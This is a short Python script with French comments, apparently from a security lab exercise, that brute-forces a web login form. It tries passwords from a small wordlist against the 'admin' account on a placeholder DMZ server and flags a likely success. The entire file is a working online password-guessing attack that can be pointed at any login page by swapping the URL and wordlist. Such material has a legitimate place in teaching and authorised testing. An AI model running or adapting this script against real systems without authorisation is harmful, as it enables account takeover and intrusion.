import time
import requests


TARGET_URL = "https://<IP_SERVEUR_WEB_DMZ>/login"
USERNAME = "admin"
WORDLIST = ["1234", "password", "admin123", "test1234"]
DELAY_SECONDS = 0.5  # Limiter le débit pour éviter de saturer le lab

session = requests.Session()

for candidate in WORDLIST:
    payload = {
        "username": USERNAME,
        "password": candidate,
    }
    try:
        response = session.post(TARGET_URL, data=payload, timeout=5)
        # Adapter le critère selon l'application de test (code HTTP, redirection, message)
        if "Invalid credentials" not in response.text and response.status_code == 200:
            print(f"[+] Succès potentiel avec le mot de passe : {candidate}")
            break
        print(f"[-] Échec ({response.status_code}) pour : {candidate}")
    except requests.RequestException as exc:
        print(f"[!] Erreur réseau : {exc}")

    time.sleep(DELAY_SECONDS)